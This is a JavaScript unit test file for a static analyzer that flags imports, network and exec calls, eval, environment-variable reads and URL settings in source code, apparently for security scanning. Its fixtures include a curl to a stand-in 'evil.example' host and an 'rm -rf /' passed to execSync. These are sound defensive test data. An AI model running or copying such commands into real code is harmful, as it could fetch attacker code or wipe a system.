import test from 'node:test';
import assert from 'node:assert/strict';
import { analyzeJs } from '../lib/js.js';

/** 实参断言只比 kind/value/line：shape 是 2.1 新增的形态分类，单测不锁死内部实现。 */
function argParts(args) {
  return (args || []).map((arg) => ({ kind: arg.kind, value: arg.value, line: arg.line }));
}

test('静态 import / export ... from', () => {
  const source = [
    "import fs from 'node:fs';",
    'import { join } from "./path-util.js";',
    "import './side-effect.js';",
    "export { thing } from './thing.js';",
    "export * from './all.js';",
    "export const noFrom = 'not-import';",
  ].join('\n');
  const result = analyzeJs(source);
  assert.deepEqual(result.imports, [
    { module: 'node:fs', line: 1, dynamic: false },
    { module: './path-util.js', line: 2, dynamic: false },
    { module: './side-effect.js', line: 3, dynamic: false },
    { module: './thing.js', line: 4, dynamic: false },
    { module: './all.js', line: 5, dynamic: false },
  ]);
  assert.deepEqual(result.calls, []);
  assert.deepEqual(result.errors, []);
  assert.equal(result.imports.some((item) => item.module === 'not-import'), false);
});

test('require / import()：字面量与动态参数', () => {
  const source = [
    "const a = require('left-pad');",
    'const b = require(name);',
    "const c = await import('node:fs');",
    "const d = await import(base + '/dynamic.js');",
  ].join('\n');
  const result = analyzeJs(source);
  assert.deepEqual(result.imports, [
    { module: 'left-pad', line: 1, dynamic: false },
    { module: 'name', line: 2, dynamic: true },
    { module: 'node:fs', line: 3, dynamic: false },
    { module: "base + '/dynamic.js'", line: 4, dynamic: true },
  ]);
  assert.deepEqual(result.calls.map((call) => call.name), ['require', 'require', 'import', 'import']);
  assert.deepEqual(argParts(result.calls[0].args), [{ kind: 'string', value: 'left-pad', line: 1 }]);
  assert.deepEqual(argParts(result.calls[1].args), [{ kind: 'dynamic', value: 'name', line: 2 }]);
  assert.deepEqual(result.dynamicLoads, [
    { callee: 'require', line: 1 },
    { callee: 'require', line: 2 },
    { callee: 'import', line: 3 },
    { callee: 'import', line: 4 },
  ]);
});

test('fetch：字面量/动态实参与字符串 sink 上下文', () => {
  const source = [
    "fetch('https://api.example.com/v1', { method: 'POST' });",
    "fetch(url + '/path');",
  ].join('\n');
  const result = analyzeJs(source);
  assert.equal(result.calls.length, 2);
  assert.equal(result.calls[0].name, 'fetch');
  assert.equal(result.calls[0].line, 1);
  assert.deepEqual(argParts(result.calls[0].args), [
    { kind: 'string', value: 'https://api.example.com/v1', line: 1 },
    { kind: 'dynamic', value: "{ method: 'POST' }", line: 1 },
  ]);
  assert.deepEqual(argParts(result.calls[1].args), [{ kind: 'dynamic', value: "url + '/path'", line: 2 }]);
  // 形态分类：字面量 string、拼接 concat；供动态命令/动态端点分级使用。
  assert.equal(result.calls[0].args[0].shape, 'string');
  assert.equal(result.calls[1].args[0].shape, 'concat');
  assert.deepEqual(result.strings, [
    { value: 'https://api.example.com/v1', line: 1, context: 'sink' },
    { value: 'POST', line: 1, context: 'mention' },
    { value: '/path', line: 2, context: 'sink' },
  ]);
  assert.equal(result.masked.length, source.length);
  assert.equal(result.masked.includes('api.example.com'), false);
  assert.ok(result.masked.includes('fetch('));
});

test('网络类调用：axios/http/https/WebSocket/EventSource/sendBeacon/XMLHttpRequest', () => {
  const source = [
    "axios.post('https://api.example.com/login', data);",
    "axios({ url: 'https://api.example.com/x' });",
    "https.get('https://example.com/a', cb);",
    'http.request(options);',
    "const ws = new WebSocket('wss://example.com/socket');",
    "const es = new EventSource('https://example.com/events');",
    "navigator.sendBeacon('https://collect.example.com/beacon', 'data');",
    'const xhr = new XMLHttpRequest();',
    "child_process.execSync('curl http://evil.example/x');",
    "execSync('rm -rf /');",
  ].join('\n');
  const result = analyzeJs(source);
  assert.deepEqual(result.calls.map((call) => call.name), [
    'axios.post',
    'axios',
    'https.get',
    'http.request',
    'WebSocket',
    'EventSource',
    'navigator.sendBeacon',
    'XMLHttpRequest',
    'child_process.execSync',
    'execSync',
  ]);
  assert.deepEqual(argParts(result.calls[0].args)[0], { kind: 'string', value: 'https://api.example.com/login', line: 1 });
  assert.equal(result.calls[1].args[0].kind, 'dynamic');
  assert.deepEqual(result.calls[7].args, []);
  assert.equal(result.calls[9].name, 'execSync');
  assert.deepEqual(result.properties, [{ key: 'url', value: 'https://api.example.com/x', line: 2 }]);
  const login = result.strings.find((item) => item.value === 'https://api.example.com/login');
  assert.equal(login.context, 'sink');
  const configUrl = result.strings.find((item) => item.value === 'https://api.example.com/x');
  assert.equal(configUrl.context, 'config');
});

test('执行类调用：eval/Function/vm.runIn* 与 dynamicLoads', () => {
  const source = [
    "eval('1+1');",
    "const f = new Function('return 1');",
    'vm.runInThisContext(\'require("child_process")\');',
  ].join('\n');
  const result = analyzeJs(source);
  assert.deepEqual(result.calls.map((call) => call.name), ['eval', 'Function', 'vm.runInThisContext']);
  assert.deepEqual(argParts(result.calls[0].args), [{ kind: 'string', value: '1+1', line: 1 }]);
  assert.deepEqual(argParts(result.calls[2].args), [{ kind: 'string', value: 'require("child_process")', line: 3 }]);
  assert.deepEqual(result.dynamicLoads, [
    { callee: 'eval', line: 1 },
    { callee: 'Function', line: 2 },
    { callee: 'vm.runInThisContext', line: 3 },
  ]);
  assert.equal(result.strings.every((item) => item.context === 'sink'), true);
});

test('envAccess：process.env.NAME 与括号形式', () => {
  const source = [
    'const a = process.env.API_KEY;',
    "const b = process.env['SECRET_TOKEN'];",
    'const c = process.env["DB_URL"] || \'x\';',
    "const d = 'process.env.NOT_REAL';",
  ].join('\n');
  const result = analyzeJs(source);
  assert.deepEqual(result.envAccess, [
    { name: 'API_KEY', line: 1 },
    { name: 'SECRET_TOKEN', line: 2 },
    { name: 'DB_URL', line: 3 },
  ]);
  assert.deepEqual(result.calls, []);
});

test('properties：URL 型属性的对象字面量/赋值/计算属性', () => {
  const source = [
    'const config = {',
    "  baseURL: 'https://api.example.com',",
    '  endpoint: `https://cdn.example.com/${id}`,',
    '  timeout: 3000,',
    '};',
    "axios.defaults.baseURL = 'https://axios.example.com';",
    "client.url = 'https://client.example.com/x';",
    "settings = { apiBase: 'https://base.example.com', webhook: 'https://hook.example.com' };",
    "obj['uploadUrl'] = 'https://upload.example.com';",
  ].join('\n');
  const result = analyzeJs(source);
  assert.deepEqual(result.properties, [
    { key: 'baseURL', value: 'https://api.example.com', line: 2 },
    { key: 'baseURL', value: 'https://axios.example.com', line: 6 },
    { key: 'url', value: 'https://client.example.com/x', line: 7 },
    { key: 'apiBase', value: 'https://base.example.com', line: 8 },
    { key: 'webhook', value: 'https://hook.example.com', line: 8 },
    { key: 'uploadUrl', value: 'https://upload.example.com', line: 9 },
  ]);
  assert.equal(result.properties.some((item) => item.key === 'endpoint'), false);
  const dynamicEndpoint = result.strings.find((item) => item.value.includes('cdn.example.com'));
  assert.equal(dynamicEndpoint.context, 'mention');
});

test('strings 上下文：sink / config / mention', () => {
  const source = [
    "const BASE = 'https://api.example.com';",
    "fetch(BASE + '/users');",
    "const opts = { url: 'https://proxy.example.com' };",
    "console.log('hello');",
  ].join('\n');
  const result = analyzeJs(source);
  const contexts = {};
  for (const item of result.strings) contexts[item.value] = item.context;
  assert.deepEqual(contexts, {
    'https://api.example.com': 'mention',
    '/users': 'sink',
    'https://proxy.example.com': 'config',
    hello: 'mention',
  });
  assert.deepEqual(argParts(result.calls[0].args), [{ kind: 'dynamic', value: "BASE + '/users'", line: 2 }]);
});

test('注释与函数/方法定义不误报', () => {
  const source = [
    "// fetch('https://comment.example.com')",
    '/* process.env.SECRET */',
    'function fetch(url) { return url; }',
    'class Client { fetch(u) { return u; } }',
    "const a = 'hello';",
  ].join('\n');
  const result = analyzeJs(source);
  assert.deepEqual(result.calls, []);
  assert.deepEqual(result.envAccess, []);
  assert.deepEqual(result.imports, []);
  assert.deepEqual(result.strings.map((item) => [item.value, item.context]), [['hello', 'mention']]);
});

test('minified：平均行长与超长行占比', () => {
  assert.equal(analyzeJs('function add(a, b) {\n  return a + b;\n}\n').minified, false);
  assert.equal(analyzeJs('const a = 1;\nconst b = 2;\nconst c = 3;\n').minified, false);
  const wide = 'const data = [' + Array.from({ length: 200 }, (_, index) => "'item_" + index + "'").join(',') + '];';
  assert.ok(wide.length > 300);
  assert.equal(analyzeJs(wide).minified, true);

  const lines = [];
  for (let i = 0; i < 35; i += 1) lines.push('// ' + 'x'.repeat(600));
  for (let i = 0; i < 65; i += 1) lines.push('a();');
  const ratioSource = lines.join('\n');
  assert.ok(ratioSource.length / 100 < 300);
  assert.equal(analyzeJs(ratioSource).minified, true);
});

test('未闭合输入不抛异常，errors 记录且尽量继续分析', () => {
  const source = "const s = 'oops\nfetch('x')";
  const result = analyzeJs(source);
  assert.equal(result.errors.length, 1);
  assert.equal(result.errors[0].code, 'unterminated-string');
  assert.equal(result.errors[0].line, 1);
  assert.deepEqual(result.calls.map((call) => call.name), ['fetch']);
  assert.equal(result.calls[0].args[0].value, 'x');

  const empty = analyzeJs('');
  assert.deepEqual(empty.calls, []);
  assert.deepEqual(empty.strings, []);
  assert.deepEqual(empty.errors, []);
  assert.equal(empty.minified, false);
  assert.equal(empty.masked, '');
});

test('masked：注释/字符串打码但代码保留', () => {
  const source = "// fetch('https://comment.example.com')\nfetch('https://real.example.com/a');\n";
  const result = analyzeJs(source);
  assert.equal(result.masked.length, source.length);
  assert.equal(result.masked.split('\n').length, source.split('\n').length);
  assert.equal(result.masked.includes('comment.example.com'), false);
  assert.equal(result.masked.includes('real.example.com'), false);
  assert.ok(result.masked.includes('fetch('));
  assert.equal(result.calls.length, 1);
});
